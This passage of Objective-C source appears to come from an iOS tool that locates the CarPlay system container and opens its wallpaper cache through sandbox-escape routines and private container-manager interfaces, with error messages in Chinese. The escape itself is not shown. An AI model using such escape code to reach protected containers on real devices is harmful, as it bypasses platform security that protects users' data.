        if (listingString.length) gCPKInodeRoots += 1;
        NSArray<NSString *> *candidates = [listingString componentsSeparatedByString:@"\n"];
        for (NSString *candidate in candidates) {
            if (!candidate.length) continue;
            gCPKInodeCandidates += 1;
            @autoreleasepool {
                NSString *link = nil;
                int64_t handle = 0;
                if (!CPKContainerCacheThroughEscape(CPKCanonicalTargetPath(candidate), &link, &handle)) {
                    gCPKLastEscapeError = -5;
                    continue;
                }
                gCPKEscapedCandidates += 1;
                gCPKCarPlayCandidates += 1;
                gCPKCarPlayContainerPath = [candidate copy];
                CPKEndEscape(handle);
                [[NSUserDefaults standardUserDefaults] setObject:candidate forKey:kCPKContainerDefaultsKey];
                [[NSUserDefaults standardUserDefaults] synchronize];
                return candidate;
            }
        }
    }

    CPKUpdateScanSummary();
    return nil;
}

#pragma mark - Public C API

static void CPKSetError(char **errorOut, NSString *message) {
    if (!errorOut) return;
    const char *utf8 = message.UTF8String ?: "unknown error";
    *errorOut = strdup(utf8);
}

int64_t CarPlayKamuiOpenWallpaperDirectory(char **linkOut, char **errorOut) {
    if (linkOut) *linkOut = NULL;
    if (errorOut) *errorOut = NULL;

    NSString *osVersion = NSProcessInfo.processInfo.operatingSystemVersionString;
    if (!CPKPrepare()) {
        NSString *group = CPKGroupID() ?: @"(none)";
        NSString *message = [NSString stringWithFormat:
            @"App Group 或系统容器接口不可用（iOS %@；App Group=%@；MCM=%@）",
            osVersion, group, gCPKMCM.create ? @"loaded" : @"unavailable"];
        CPKSetError(errorOut, message);
        return -2;
    }

    NSString *container = CPKFindCarPlayContainer();
    if (!container) {
        NSString *summary = gCPKScanSummary ?: @"scan summary unavailable";
        NSString *prefix = gCPKCarPlayContainerPath.length
            ? @"已找到 CarPlay 容器，但未找到系统壁纸缓存目录"
            : @"未找到 CarPlay 容器或系统壁纸缓存";
        NSString *message = [NSString stringWithFormat:
            @"%@（%@；iOS %@）", prefix, summary, osVersion];
        CPKSetError(errorOut, message);
        return -4;
    }

    NSString *link = nil;
    int64_t handle = 0;
    if (!CPKContainerCacheThroughEscape(container, &link, &handle)) {
        NSString *summary = gCPKScanSummary ?: @"scan summary unavailable";
        NSString *message = [NSString stringWithFormat:
            @"CarPlay 壁纸缓存访问授权失败（%@；iOS %@）",
            summary, osVersion];
        CPKSetError(errorOut, message);
        return -3;
    }

    if (!link.length || !CPKStatDirectory(link)) {
        CPKEndEscape(handle);
        CPKSetError(errorOut, @"CarPlay 壁纸缓存目录当前不存在或未能读取");
        return -5;
    }

    if (!linkOut) {
        CPKEndEscape(handle);
        return -6;
    }
    char *copied = strdup(link.fileSystemRepresentation);
    if (!copied) {
        CPKEndEscape(handle);
        CPKSetError(errorOut, @"内存不足，未能返回壁纸目录路径");
        return -6;
    }
    *linkOut = copied;
    return handle;
}

void CarPlayKamuiClose(int64_t handle) {
    CPKEndEscape(handle);
}

void CarPlayKamuiFree(char *pointer) {
    if (pointer) free(pointer);
}

char *CarPlayKamuiCopyGroupID(void) {
    NSString *group = CPKGroupID();
    if (!group.length) return NULL;
    return strdup(group.UTF8String);
}
